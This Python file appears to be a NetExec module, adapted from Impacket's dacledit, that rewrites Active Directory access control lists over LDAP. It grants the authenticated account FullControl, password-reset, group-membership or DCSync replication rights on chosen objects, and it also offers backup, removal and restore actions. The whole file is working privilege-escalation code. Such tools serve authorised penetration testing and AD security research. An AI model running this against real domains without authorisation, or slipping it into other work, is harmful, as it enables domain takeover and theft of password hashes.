import binascii
import json
import datetime
from enum import Enum
from impacket.ldap import ldaptypes
from impacket.ldap.ldap import MODIFY_REPLACE, escape_filter_chars
from impacket.ldap.ldapasn1 import SDFlagsControl
from impacket.uuid import string_to_bin
from nxc.helpers.misc import CATEGORY
from nxc.helpers.path import sanitize_path_component
from nxc.parsers.ldap_results import parse_result_attributes
from nxc.paths import TMP_PATH
import traceback
from os.path import isfile, join


class NXCModule:
    """Edit the Discretionary Access Control List of one or multiple objects.

    Inspired by Impacket's dacledit.py, adapted to an LDAPConnection session with multiple-target support.
    """

    # Extended-rights GUIDs used in object-specific ACEs
    # https://learn.microsoft.com/en-us/windows/win32/adschema/a-rightsguid
    class RIGHTS_GUID(Enum):
        WriteMembers = "bf9679c0-0de6-11d0-a285-00aa003049e2"
        ResetPassword = "00299570-246d-11d0-a768-00aa006e0529"
        DS_Replication_Get_Changes = "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2"
        DS_Replication_Get_Changes_All = "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2"

    FULL_CONTROL = 0xF01FF

    name = "dacledit"
    description = "Edit the Discretionary Access Control List of objects, granting rights to the authenticated account. A backup is written before each modification."
    supported_protocols = ["ldap"]
    category = CATEGORY.PRIVILEGE_ESCALATION

    def __init__(self, context=None, module_options=None):
        self.context = context
        self.module_options = module_options

        # Initialize module variables
        self.principal_sAMAccountName = None
        self.principal_sid = None
        self.action = "backup"
        self.ace_type = "allowed"
        self.rights = None
        self.backup_file = None

    def options(self, context, module_options):
        """
        A backup is written before each modification.

        TARGET          The object to edit: sAMAccountName, distinguished name, or domain name
        ACTION          The action to realise on the DACL (backup, write, remove, restore)
        ACE_TYPE        The type of ACE to add or remove (Allowed or Denied)
        RIGHTS          The right to add or remove ('FullControl', 'ResetPassword', 'WriteMembers', 'DCSync')
        FILE            Backup file to write, or the backup file to restore (required for restore)
        """
        context.log.debug(f"module_options: {module_options}")

        if not module_options:
            context.log.fail("Select an option, example: -M dacledit -o TARGET=Administrator ACTION=write")
            return False

        self.backup_file = None

        if "ACTION" in module_options:
            self.action = module_options["ACTION"].strip().lower()
        if self.action not in ("backup", "write", "remove", "restore"):
            context.log.fail("ACTION must be one of: backup, write, remove, restore")
            return False

        for unsupported in ("PRINCIPAL", "RIGHTS_GUID", "MASK", "INHERITANCE"):
            if unsupported in module_options:
                context.log.fail(f"{unsupported} is not supported")
                return False

        if "ACE_TYPE" in module_options:
            self.ace_type = module_options["ACE_TYPE"].strip().lower()
        if self.ace_type not in ("allowed", "denied"):
            context.log.fail("ACE_TYPE must be allowed or denied")
            return False

        if "RIGHTS" in module_options:
            self.rights = module_options["RIGHTS"].strip()
            for canonical in ("FullControl", "ResetPassword", "WriteMembers", "DCSync"):
                if self.rights.lower() == canonical.lower():
                    self.rights = canonical
        if self.rights is not None and self.rights not in ("FullControl", "ResetPassword", "WriteMembers", "DCSync"):
            context.log.fail("RIGHTS must be one of: FullControl, ResetPassword, WriteMembers, DCSync")
            return False
        if "FILE" in module_options:
            self.backup_file = module_options["FILE"]

        if self.action in ("write", "remove") and self.rights is None:
            self.rights = "FullControl"
        if self.action == "restore" and not self.backup_file:
            context.log.fail("FILE is required for the restore action")
            return False

        self.targets = []

        if "TARGET" in module_options:
            context.log.debug("There is a target specified!")
            if isfile(module_options["TARGET"]):
                try:
                    with open(module_options["TARGET"], encoding="utf-8") as target_file:
                        for line in target_file:
                            if not line.strip():
                                continue
                            context.log.debug(f"Adding target from file: {line}")
                            self.targets.append(line.strip())
                except Exception:
                    context.log.fail("The file doesn't exist or cannot be opened.")
            else:
                context.log.debug(f"Adding target: {module_options['TARGET']}")
                self.targets.append(module_options["TARGET"].strip())

        if not self.targets and self.action != "restore":
            context.log.fail("No target specified, please specify at least one target with the TARGET option.")
            return False
        if self.backup_file and len(self.targets) > 1 and self.action in ("backup", "write", "remove"):
            context.log.fail("FILE can only be used with a single target")
            return False

    def target_filter(self, target):
        if "=" in target and ("," in target or target.upper().startswith(("CN=", "OU=", "DC="))):
            return f"(distinguishedName={escape_filter_chars(target)})"
        domain = (self.connection.domain or "").lower()
        if domain and target.lower() in (domain, domain.split(".")[0]) and self.connection.baseDN:
            return f"(distinguishedName={escape_filter_chars(self.connection.baseDN)})"
        return f"(sAMAccountName={escape_filter_chars(target)})"

    def on_login(self, context, connection):
        """On a successful LDAP login we search for the targets' distinguished names and security descriptors, and for the authenticated account's SID"""
        self.context = context
        self.connection = connection

        if self.action == "restore":
            self.restore()
            return

        # The trustee is always the authenticated account for write/remove
        if self.action in ("write", "remove"):
            self.principal_sAMAccountName = connection.username.split("@")[0].split("\\")[-1] if connection.username else None
            if not self.principal_sAMAccountName:
                context.log.fail("Cannot determine the authenticated account")
                return
            try:
                resp = connection.search(
                    searchFilter=f"(sAMAccountName={escape_filter_chars(self.principal_sAMAccountName)})",
                    attributes=["objectSid"],
                )
                resp_parsed = parse_result_attributes(resp)[0]
                self.principal_sid = resp_parsed["objectSid"]
                context.log.highlight(f"Found principal SID: {self.principal_sid}")
            except Exception as e:
                context.log.fail(f"Principal SID not found in LDAP ({self.principal_sAMAccountName})")
                context.log.debug(f"Exception: {e}, {traceback.format_exc()}")
                return

        # Searching for the targets SID and their Security Descriptors
        for target in self.targets:
            try:
                # Searching for target account with its security descriptor
                resp = connection.search(
                    searchFilter=self.target_filter(target),
                    attributes=["distinguishedName", "nTSecurityDescriptor"],
                    searchControls=[SDFlagsControl(criticality=False, flags=0x04)],
                )
                resp_parsed = parse_result_attributes(resp)[0]

                # Extract security descriptor data
                target_principal_dn = resp_parsed["distinguishedName"]
                principal_raw_security_descriptor = resp_parsed["nTSecurityDescriptor"]
                principal_security_descriptor = ldaptypes.SR_SECURITY_DESCRIPTOR(data=principal_raw_security_descriptor)
                context.log.highlight(f"Target principal found in LDAP ({target_principal_dn})")
            except Exception as e:
                context.log.fail(f"Target SID not found in LDAP ({target})")
                context.log.debug(f"Exception: {e}, {traceback.format_exc()}")
                continue

            if self.action == "backup":
                self.backup(target, target_principal_dn, principal_raw_security_descriptor)
            elif self.action == "write":
                self.write(target, target_principal_dn, principal_raw_security_descriptor, principal_security_descriptor)
            elif self.action == "remove":
                self.remove(target, target_principal_dn, principal_raw_security_descriptor, principal_security_descriptor)

    def backup(self, target, target_principal_dn, principal_raw_security_descriptor, filename=None):
        if not isinstance(principal_raw_security_descriptor, bytes):
            self.context.log.fail("Invalid security descriptor, cannot back it up")
            return False
        backup = {}
        backup["sd"] = binascii.hexlify(principal_raw_security_descriptor).decode("latin-1")
        backup["dn"] = str(target_principal_dn)

        timestamp = datetime.datetime.now().strftime("%Y%m%d-%H%M%S-%f")
        filename = filename or self.backup_file or join(TMP_PATH, f"dacledit-{timestamp}-{sanitize_path_component(target)}.bak")
        try:
            with open(filename, "w", encoding="latin-1") as outfile:
                json.dump(backup, outfile)
        except OSError as e:
            self.context.log.fail(f"Could not write the DACL backup {filename}: {e}")
            return False
        self.context.log.highlight(f"DACL backed up to {filename}")
        return True

    # Pushes a modified Security Descriptor to the target object
    def modify_security_descriptor(self, dn, security_descriptor):
        try:
            self.connection.ldap_connection.modify(
                dn,
                {"nTSecurityDescriptor": [(MODIFY_REPLACE, [security_descriptor.getData()])]},
                controls=[SDFlagsControl(criticality=False, flags=0x04)],
            )
        except Exception as e:
            self.context.log.fail(f"Could not modify the DACL on {dn}: {e}")
            return False
        self.context.log.success(f"DACL modified on {dn}")
        return True

    # Builds the ACEs matching the requested rights
    def build_aces(self):
        if not self.principal_sid:
            return []
        if self.rights == "FullControl":
            return [self.create_ace(self.FULL_CONTROL, self.principal_sid, self.ace_type)]
        return [self.create_object_ace(guid, self.principal_sid, self.ace_type) for guid in self.build_guids_for_rights()]

    # Adds the requested ACEs to the target DACL
    def write(self, target, target_dn, raw_security_descriptor, security_descriptor):
        if not isinstance(security_descriptor["Dacl"], ldaptypes.ACL):
            self.context.log.fail(f"Target {target_dn} has no DACL, refusing to modify it")
            return
        try:
            aces = self.build_aces()
        except Exception as e:
            self.context.log.fail(f"Could not build the ACE: {e}")
            return
        if not aces:
            self.context.log.fail(f"No ACE could be built for the rights {self.rights}")
            return
        dacl = security_descriptor["Dacl"]
        new_aces = [ace for ace in aces if not any(self.ace_matches(existing, ace) for existing in dacl.aces)]
        if not new_aces:
            self.context.log.display(f"The requested ACE(s) for {self.principal_sAMAccountName} are already present on {target_dn}")
            return
        if any(ace["AceType"] in (ldaptypes.ACCESS_ALLOWED_OBJECT_ACE.ACE_TYPE, ldaptypes.ACCESS_DENIED_OBJECT_ACE.ACE_TYPE) for ace in new_aces):
            dacl["AclRevision"] = 4
        if self.ace_type == "denied":
            dacl.aces[0:0] = new_aces
        else:
            dacl.aces.extend(new_aces)
        if not self.backup(target, target_dn, raw_security_descriptor):
            return
        if self.modify_security_descriptor(target_dn, security_descriptor):
            self.context.log.success(f"Added {len(new_aces)} ACE(s) for {self.principal_sAMAccountName} on {target_dn}")

    # Removes the ACEs matching the requested rights from the target DACL
    def remove(self, target, target_dn, raw_security_descriptor, security_descriptor):
        if not isinstance(security_descriptor["Dacl"], ldaptypes.ACL):
            self.context.log.fail(f"Target {target_dn} has no DACL, refusing to modify it")
            return
        try:
            templates = self.build_aces()
        except Exception as e:
            self.context.log.fail(f"Could not build the ACE: {e}")
            return
        if not templates:
            self.context.log.fail(f"No ACE could be built for the rights {self.rights}")
            return
        remaining = [ace for ace in security_descriptor["Dacl"].aces if not any(self.ace_matches(ace, template) for template in templates)]
        removed = len(security_descriptor["Dacl"].aces) - len(remaining)
        if removed == 0:
            self.context.log.fail(f"No matching ACE for {self.principal_sAMAccountName} on {target_dn}")
            return
        security_descriptor["Dacl"].aces = remaining
        if not self.backup(target, target_dn, raw_security_descriptor):
            return
        if self.modify_security_descriptor(target_dn, security_descriptor):
            self.context.log.success(f"Removed {removed} ACE(s) for {self.principal_sAMAccountName} on {target_dn}")

    # Checks if an ACE matches a template ACE
    def ace_matches(self, ace, template):
        if ace["AceType"] != template["AceType"]:
            return False
        inherit_flags = ldaptypes.ACE.OBJECT_INHERIT_ACE | ldaptypes.ACE.CONTAINER_INHERIT_ACE
        if (ace["AceFlags"] & ~inherit_flags) != (template["AceFlags"] & ~inherit_flags):
            return False
        if ace["Ace"]["Mask"]["Mask"] != template["Ace"]["Mask"]["Mask"]:
            return False
        if ace["Ace"]["Sid"].formatCanonical() != template["Ace"]["Sid"].formatCanonical():
            return False
        if "Flags" in ace["Ace"].fields and "Flags" in template["Ace"].fields and ace["Ace"]["Flags"] != template["Ace"]["Flags"]:
            return False
        if "InheritedObjectType" in ace["Ace"].fields and "InheritedObjectType" in template["Ace"].fields and ace["Ace"]["InheritedObjectType"] != template["Ace"]["InheritedObjectType"]:
            return False
        if "ObjectType" in ace["Ace"].fields and "ObjectType" in template["Ace"].fields:
            return ace["Ace"]["ObjectType"] == template["Ace"]["ObjectType"]
        return True

    # Builds a standard ACE for the requested access mask and principal
    def create_ace(self, access_mask, sid, ace_type):
        nace = ldaptypes.ACE()
        if ace_type == "allowed":
            nace["AceType"] = ldaptypes.ACCESS_ALLOWED_ACE.ACE_TYPE
            acedata = ldaptypes.ACCESS_ALLOWED_ACE()
        else:
            nace["AceType"] = ldaptypes.ACCESS_DENIED_ACE.ACE_TYPE
            acedata = ldaptypes.ACCESS_DENIED_ACE()
        nace["AceFlags"] = 0x00
        acedata["Mask"] = ldaptypes.ACCESS_MASK()
        acedata["Mask"]["Mask"] = access_mask
        acedata["Sid"] = ldaptypes.LDAP_SID()
        acedata["Sid"].fromCanonical(sid)
        nace["Ace"] = acedata
        return nace

    # Builds an object-specific ACE for an extended right
    def create_object_ace(self, privguid, sid, ace_type):
        nace = ldaptypes.ACE()
        if ace_type == "allowed":
            nace["AceType"] = ldaptypes.ACCESS_ALLOWED_OBJECT_ACE.ACE_TYPE
            acedata = ldaptypes.ACCESS_ALLOWED_OBJECT_ACE()
        else:
            nace["AceType"] = ldaptypes.ACCESS_DENIED_OBJECT_ACE.ACE_TYPE
            acedata = ldaptypes.ACCESS_DENIED_OBJECT_ACE()
        nace["AceFlags"] = 0x00
        acedata["Mask"] = ldaptypes.ACCESS_MASK()
        if privguid == self.RIGHTS_GUID.WriteMembers.value:
            acedata["Mask"]["Mask"] = ldaptypes.ACCESS_ALLOWED_OBJECT_ACE.ADS_RIGHT_DS_READ_PROP + ldaptypes.ACCESS_ALLOWED_OBJECT_ACE.ADS_RIGHT_DS_WRITE_PROP
        else:
            acedata["Mask"]["Mask"] = ldaptypes.ACCESS_ALLOWED_OBJECT_ACE.ADS_RIGHT_DS_CONTROL_ACCESS
        acedata["ObjectType"] = string_to_bin(privguid)
        acedata["InheritedObjectType"] = b""
        acedata["Sid"] = ldaptypes.LDAP_SID()
        acedata["Sid"].fromCanonical(sid)
        acedata["Flags"] = ldaptypes.ACCESS_ALLOWED_OBJECT_ACE.ACE_OBJECT_TYPE_PRESENT
        nace["Ace"] = acedata
        return nace

    # Restores a DACL from a backup file
    def restore(self):
        try:
            with open(self.backup_file, encoding="latin-1") as infile:
                backup = json.load(infile)
            target_dn = backup["dn"]
            if not isinstance(target_dn, str) or not target_dn:
                raise ValueError("the backup has no target distinguishedName")
            security_descriptor = ldaptypes.SR_SECURITY_DESCRIPTOR(data=binascii.unhexlify(backup["sd"].encode("latin-1")))
        except Exception as e:
            self.context.log.fail(f"Could not read the DACL backup {self.backup_file}: {e}")
            return
        try:
            resp = self.connection.search(
                searchFilter=f"(distinguishedName={escape_filter_chars(target_dn)})",
                attributes=["nTSecurityDescriptor"],
                searchControls=[SDFlagsControl(criticality=False, flags=0x04)],
            )
            current_raw_security_descriptor = parse_result_attributes(resp)[0]["nTSecurityDescriptor"]
        except Exception as e:
            self.context.log.fail(f"Could not read the current DACL of {target_dn}, refusing to restore: {e}")
            return
        current_backup = join(TMP_PATH, f"dacledit-{datetime.datetime.now().strftime('%Y%m%d-%H%M%S-%f')}-restore.bak")
        if not self.backup(target_dn, target_dn, current_raw_security_descriptor, current_backup):
            return
        if not self.modify_security_descriptor(target_dn, security_descriptor):
            return

    def build_guids_for_rights(self):
        _rights_guids = []
        if self.rights == "WriteMembers":
            _rights_guids = [self.RIGHTS_GUID.WriteMembers.value]
        elif self.rights == "ResetPassword":
            _rights_guids = [self.RIGHTS_GUID.ResetPassword.value]
        elif self.rights == "DCSync":
            _rights_guids = [
                self.RIGHTS_GUID.DS_Replication_Get_Changes.value,
                self.RIGHTS_GUID.DS_Replication_Get_Changes_All.value,
            ]
        self.context.log.debug(f"Built GUID: {_rights_guids}")
        return _rights_guids
